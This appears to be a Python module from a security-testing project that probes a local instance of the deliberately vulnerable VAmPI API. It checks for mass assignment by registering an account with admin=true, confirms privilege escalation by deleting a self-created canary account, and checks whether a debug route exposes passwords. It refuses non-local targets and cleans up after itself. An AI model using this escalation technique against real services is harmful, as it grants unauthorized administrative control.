"""
property_authorization.py
========================
VAmPI-focused detector for API3:2023 - Broken Object Property Level
Authorization (BOPLA).

Checks:
1. Mass Assignment: attempts to register a generated test account with
   admin=true, then verifies the stored property through VAmPI's debug route.
2. Privilege-escalation impact: checks that a regular account cannot delete a
   generated canary, while the mass-assigned account can. The canary's removal
   is verified through the debug user list.
3. Sensitive-property exposure: checks whether /users/v1/_debug returns a
   password property in user records. Values are never printed or stored.

Safety:
- The script refuses non-local targets by default.
- It creates uniquely named test accounts and targets only its own canary.
- It never deletes name1, name2, admin, or any pre-existing account.
- It attempts to remove its generated accounts at the end.
- It does not print JWTs or password values.

Run against your own local VAmPI instance:
    python -m modules.property_authorization

Requires:
    pip install requests
"""

from __future__ import annotations

import secrets
import time
from typing import Any
from urllib.parse import quote

import requests

from core.safety import local_api_origin, local_api_request


# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

BASE_URL = "http://localhost:5000"
REQUEST_TIMEOUT = 10
REQUEST_DELAY = 0.2

# Known regular VAmPI test account. It is used only as a negative control.
CONTROL_USER = {
    "username": "name1",
    "password": "pass1",
}

CATEGORY_API3 = "API3:2023 - Broken Object Property Level Authorization"


# ---------------------------------------------------------------------------
# Common helpers
# ---------------------------------------------------------------------------


def ensure_local_target(base_url: str = BASE_URL) -> str:
    """Refuse to run destructive checks against a non-loopback host."""
    return local_api_origin(base_url)


def make_finding(
    category: str,
    endpoint: str,
    method: str,
    severity: str,
    evidence: str,
    confidence: str = "high",
) -> dict[str, str]:
    """Return the shared Finding structure used by the project."""
    return {
        "category": category,
        "endpoint": endpoint,
        "method": method,
        "severity": severity,
        "confidence": confidence,
        "evidence": evidence,
    }


def parse_json(response: requests.Response) -> Any | None:
    """Parse JSON safely; return None for invalid JSON or an empty body."""
    try:
        return response.json()
    except ValueError:
        return None


def send_request(
    method: str,
    path: str,
    *,
    json_body: dict[str, Any] | None = None,
    token: str | None = None,
    base_url: str = BASE_URL,
) -> requests.Response | None:
    """Send one request and return None on connection or timeout errors."""
    url = f"{ensure_local_target(base_url)}/{path.lstrip('/')}"
    headers = {"Accept": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"

    try:
        return local_api_request(
            method,
            url,
            json=json_body,
            headers=headers,
            timeout=REQUEST_TIMEOUT,
        )
    except requests.exceptions.RequestException:
        print(f"[!] {method} {path}: request failed.")
        return None


def login(username: str, password: str, base_url: str = BASE_URL) -> str | None:
    """Log in and return auth_token without printing the token."""
    response = send_request(
        "POST",
        "/users/v1/login",
        json_body={"username": username, "password": password},
        base_url=base_url,
    )
    if response is None or response.status_code != 200:
        return None

    data = parse_json(response)
    if not isinstance(data, dict):
        return None

    token = data.get("auth_token")
    return token if isinstance(token, str) and token else None


def register_user(
    username: str,
    password: str,
    email: str,
    *,
    admin: bool | None = None,
    base_url: str = BASE_URL,
) -> tuple[bool, str]:
    """Register a generated test account; omit admin when admin is None."""
    body: dict[str, Any] = {
        "username": username,
        "password": password,
        "email": email,
    }
    if admin is not None:
        body["admin"] = admin

    response = send_request("POST", "/users/v1/register", json_body=body, base_url=base_url)
    if response is None:
        return False, "registration request did not complete"

    data = parse_json(response)
    if not (200 <= response.status_code < 300):
        return False, f"registration returned HTTP {response.status_code}"

    if isinstance(data, dict) and data.get("status") == "success":
        return True, "registered"

    return False, f"registration returned an unexpected response (HTTP {response.status_code})"


def get_debug_users(base_url: str = BASE_URL) -> tuple[list[dict[str, Any]] | None, str | None]:
    """Read VAmPI's debug user list without printing its sensitive response."""
    response = send_request("GET", "/users/v1/_debug", base_url=base_url)
    if response is None:
        return None, "debug endpoint request did not complete"
    if response.status_code != 200:
        return None, f"debug endpoint returned HTTP {response.status_code}"

    data = parse_json(response)
    if isinstance(data, dict) and isinstance(data.get("users"), list):
        users = data["users"]
    elif isinstance(data, list):
        users = data
    else:
        return None, "debug endpoint returned an unexpected JSON shape"

    if not all(isinstance(user, dict) for user in users):
        return None, "debug endpoint contained unexpected user records"
    return users, None


def find_user(users: list[dict[str, Any]], username: str) -> dict[str, Any] | None:
    for user in users:
        if user.get("username") == username:
            return user
    return None


def delete_user(token: str, username: str, base_url: str = BASE_URL) -> requests.Response | None:
    """Delete only a username generated by this script."""
    return send_request(
        "DELETE",
        f"/users/v1/{quote(username, safe='')}",
        token=token,
        base_url=base_url,
    )


def deletion_succeeded(response: requests.Response | None) -> bool:
    if response is None or not (200 <= response.status_code < 300):
        return False
    data = parse_json(response)
    return isinstance(data, dict) and data.get("status") == "success"


def verify_user_absent(username: str, base_url: str = BASE_URL) -> tuple[bool | None, str | None]:
    """Return True if absent, False if present, None if verification failed."""
    users, error = get_debug_users(base_url)
    if users is None:
        return None, error
    return find_user(users, username) is None, None


# ---------------------------------------------------------------------------
# Main API3 checks
# ---------------------------------------------------------------------------


def check_property_authorization(base_url: str = BASE_URL) -> dict[str, list[dict[str, str]]]:
    """Test admin Mass Assignment and verify its effect using a disposable canary."""
    findings: list[dict[str, str]] = []
    incomplete: list[dict[str, str]] = []
    base_url = ensure_local_target(base_url)

    suffix = secrets.token_hex(4)
    assigned_username = f"massassign_{suffix}"
    assigned_password = f"Test_{secrets.token_urlsafe(10)}_9A"
    canary_username = f"canary_{suffix}"
    canary_password = f"Canary_{secrets.token_urlsafe(10)}_9A"

    assigned_created = False
    canary_created = False
    assigned_admin_confirmed = False
    canary_deleted = False
    mass_assignment_finding: dict[str, str] | None = None

    try:
        # Check 1: send a sensitive property during registration.
        print("--- Check 1: Mass Assignment (admin property) ---")
        ok, reason = register_user(
            assigned_username,
            assigned_password,
            f"{assigned_username}@example.test",
            admin=True,
            base_url=base_url,
        )
        if not ok:
            incomplete.append({"check": "mass_assignment", "reason": reason})
            print(f"[?] Could not create the test account: {reason}")
            return {"findings": findings, "incomplete": incomplete}
        assigned_created = True

        users, debug_error = get_debug_users(base_url)
        if users is None:
            incomplete.append({"check": "mass_assignment", "reason": debug_error or "debug verification failed"})
            print("[?] Registration succeeded, but the stored admin property could not be verified.")
            return {"findings": findings, "incomplete": incomplete}

        assigned_record = find_user(users, assigned_username)
        if assigned_record is None:
            incomplete.append({
                "check": "mass_assignment",
                "reason": "generated account was not found in the debug user list",
            })
            print("[?] Generated account was not found in the debug user list.")
            return {"findings": findings, "incomplete": incomplete}

        # Check for password-property exposure without printing any values.
        exposed_password_records = sum(1 for user in users if "password" in user)
        if exposed_password_records:
            findings.append(make_finding(
                category=CATEGORY_API3,
                endpoint="/users/v1/_debug",
                method="GET",
                severity="HIGH",
                evidence=(
                    "The debug endpoint returned user records containing a 'password' "
                    f"property for {exposed_password_records} account(s). Password values "
                    "were not recorded. The endpoint should not expose password values "
                    "or password hashes in user listings."
                ),
                confidence="high",
            ))
            print("[FINDING] /users/v1/_debug exposes a password property; values were redacted.")

        if assigned_record.get("admin") is True:
            assigned_admin_confirmed = True
            mass_assignment_finding = make_finding(
                category=CATEGORY_API3,
                endpoint="/users/v1/register",
                method="POST",
                severity="HIGH",
                evidence=(
                    f"Registration accepted an additional 'admin': true property for "
                    f"generated account '{assigned_username}', and the debug record "
                    "confirmed that the property was persisted as true."
                ),
                confidence="high",
            )
            findings.append(mass_assignment_finding)
            print(f"[MASS ASSIGNMENT FOUND] '{assigned_username}' was stored with admin=true.")
        elif assigned_record.get("admin") is False:
            print("[SAFE] The server stored the generated account with admin=false.")
            return {"findings": findings, "incomplete": incomplete}
        else:
            incomplete.append({
                "check": "mass_assignment",
                "reason": "admin property was absent or had an unexpected value",
            })
            print("[?] Stored admin property could not be interpreted.")
            return {"findings": findings, "incomplete": incomplete}

        # Check 2: confirm the negative-control account is genuinely non-admin.
        print("\n--- Check 2: Verify admin-only operation ---")
        control_token = login(CONTROL_USER["username"], CONTROL_USER["password"], base_url)
        if not control_token:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": "could not log in with the configured ordinary control account",
            })
            return {"findings": findings, "incomplete": incomplete}

        control_users, control_error = get_debug_users(base_url)
        if control_users is None:
            incomplete.append({"check": "privilege_escalation", "reason": control_error or "could not verify control account"})
            return {"findings": findings, "incomplete": incomplete}

        control_record = find_user(control_users, CONTROL_USER["username"])
        if control_record is None or control_record.get("admin") is not False:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": "configured control account is not confirmed as admin=false",
            })
            print("[!] Negative control is not verified as a regular user; stopping the comparison.")
            return {"findings": findings, "incomplete": incomplete}

        # Create a disposable normal user. Only this generated account is targeted.
        ok, reason = register_user(
            canary_username,
            canary_password,
            f"{canary_username}@example.test",
            admin=False,
            base_url=base_url,
        )
        if not ok:
            incomplete.append({"check": "privilege_escalation", "reason": reason})
            print(f"[?] Could not create the canary account: {reason}")
            return {"findings": findings, "incomplete": incomplete}
        canary_created = True

        canary_users, canary_error = get_debug_users(base_url)
        canary_record = find_user(canary_users or [], canary_username)
        if canary_users is None or canary_record is None or canary_record.get("admin") is not False:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": canary_error or "canary account was not verified as admin=false",
            })
            print("[?] Canary account could not be confirmed as a normal user.")
            return {"findings": findings, "incomplete": incomplete}

        # Negative control: name1 must be denied deleting the canary.
        time.sleep(REQUEST_DELAY)
        control_delete = delete_user(control_token, canary_username, base_url)
        if control_delete is None:
            incomplete.append({"check": "privilege_escalation", "reason": "ordinary-user delete request did not complete"})
            return {"findings": findings, "incomplete": incomplete}

        canary_is_absent, verify_error = verify_user_absent(canary_username, base_url)
        # A False value means the canary is still present after the denied request.
        if control_delete.status_code in (401, 403) and canary_is_absent is False:
            print(f"[OK] Ordinary user '{CONTROL_USER['username']}' was denied deleting the canary.")
        else:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": (
                    "negative control did not demonstrate a denied delete while the "
                    "canary remained present"
                    + (f" ({verify_error})" if verify_error else "")
                ),
            })
            print("[?] Ordinary-user negative control was inconclusive; stopping the comparison.")
            return {"findings": findings, "incomplete": incomplete}

        # Login freshly because VAmPI JWTs have a short lifetime.
        assigned_token = login(assigned_username, assigned_password, base_url)
        if not assigned_token:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": "could not obtain a fresh token for the mass-assigned account",
            })
            return {"findings": findings, "incomplete": incomplete}

        time.sleep(REQUEST_DELAY)
        elevated_delete = delete_user(assigned_token, canary_username, base_url)
        if elevated_delete is None:
            incomplete.append({"check": "privilege_escalation", "reason": "admin-only delete request did not complete"})
            return {"findings": findings, "incomplete": incomplete}

        canary_absent, verify_error = verify_user_absent(canary_username, base_url)
        if deletion_succeeded(elevated_delete) and canary_absent is True:
            canary_deleted = True
            print(f"[PRIVILEGE ESCALATION CONFIRMED] '{assigned_username}' deleted its generated canary.")
            if mass_assignment_finding is not None:
                mass_assignment_finding["evidence"] += (
                    f" A regular account ('{CONTROL_USER['username']}') was denied the "
                    f"same admin-only DELETE operation, while '{assigned_username}' "
                    "successfully deleted its generated canary; the deletion was verified."
                )
        elif elevated_delete.status_code in (401, 403):
            print("[INFO] The admin-only operation was denied; admin=true did not grant this tested privilege.")
        else:
            incomplete.append({
                "check": "privilege_escalation",
                "reason": (
                    f"delete returned HTTP {elevated_delete.status_code}, but the canary "
                    "deletion was not confirmed"
                    + (f" ({verify_error})" if verify_error else "")
                ),
            })
            print("[?] Privileged delete result was inconclusive.")

    finally:
        # Cleanup runs even when a check returns early. It targets only the
        # generated accounts whose names were created in this function.
        if canary_created:
            canary_absent_now, _ = verify_user_absent(canary_username, base_url)
            if canary_absent_now is False:
                cleanup_token = login(assigned_username, assigned_password, base_url) if assigned_created else None
                cleanup_response = (
                    delete_user(cleanup_token, canary_username, base_url) if cleanup_token else None
                )
                if not deletion_succeeded(cleanup_response):
                    incomplete.append({
                        "check": "cleanup",
                        "reason": f"generated canary '{canary_username}' may still exist",
                    })
                else:
                    canary_absent_now, _ = verify_user_absent(canary_username, base_url)
                    if canary_absent_now is not True:
                        incomplete.append({
                            "check": "cleanup",
                            "reason": f"could not verify removal of generated canary '{canary_username}'",
                        })

        if assigned_created:
            assigned_absent_now, _ = verify_user_absent(assigned_username, base_url)
            if assigned_absent_now is False:
                cleanup_token = login(assigned_username, assigned_password, base_url)
                cleanup_response = (
                    delete_user(cleanup_token, assigned_username, base_url) if cleanup_token else None
                )
                if deletion_succeeded(cleanup_response):
                    assigned_absent_after_cleanup, _ = verify_user_absent(assigned_username, base_url)
                    if assigned_absent_after_cleanup is True:
                        print(f"[CLEANUP] Removed generated account '{assigned_username}'.")
                    else:
                        incomplete.append({
                            "check": "cleanup",
                            "reason": f"delete returned success but removal of '{assigned_username}' was not verified",
                        })
                else:
                    incomplete.append({
                        "check": "cleanup",
                        "reason": f"generated account '{assigned_username}' may remain; remove it manually in local VAmPI",
                    })
                    print(f"[!] Generated account '{assigned_username}' may remain; review it in local VAmPI.")

    return {"findings": findings, "incomplete": incomplete}


# ---------------------------------------------------------------------------
# Direct execution
# ---------------------------------------------------------------------------

if __name__ == "__main__":
    ensure_local_target(BASE_URL)
    print("[*] Starting local VAmPI property-authorization checks ...\n")

    result = check_property_authorization(BASE_URL)
    findings = result["findings"]
    incomplete = result["incomplete"]

    print("\n" + "=" * 64)
    if findings:
        print(f"Detected {len(findings)} API3 finding(s):\n")
        for index, finding in enumerate(findings, start=1):
            print(f"{index}. [{finding['severity']}] {finding['method']} {finding['endpoint']}")
            print(f"   Category: {finding['category']}")
            print(f"   Confidence: {finding['confidence']}")
            print(f"   Evidence: {finding['evidence']}\n")
    else:
        print("No API3 findings were confirmed with the current checks.")

    if incomplete:
        print(f"{len(incomplete)} check(s) were incomplete and must not be treated as safe:\n")
        for index, item in enumerate(incomplete, start=1):
            print(f"{index}. {item}")

    print("=" * 64)
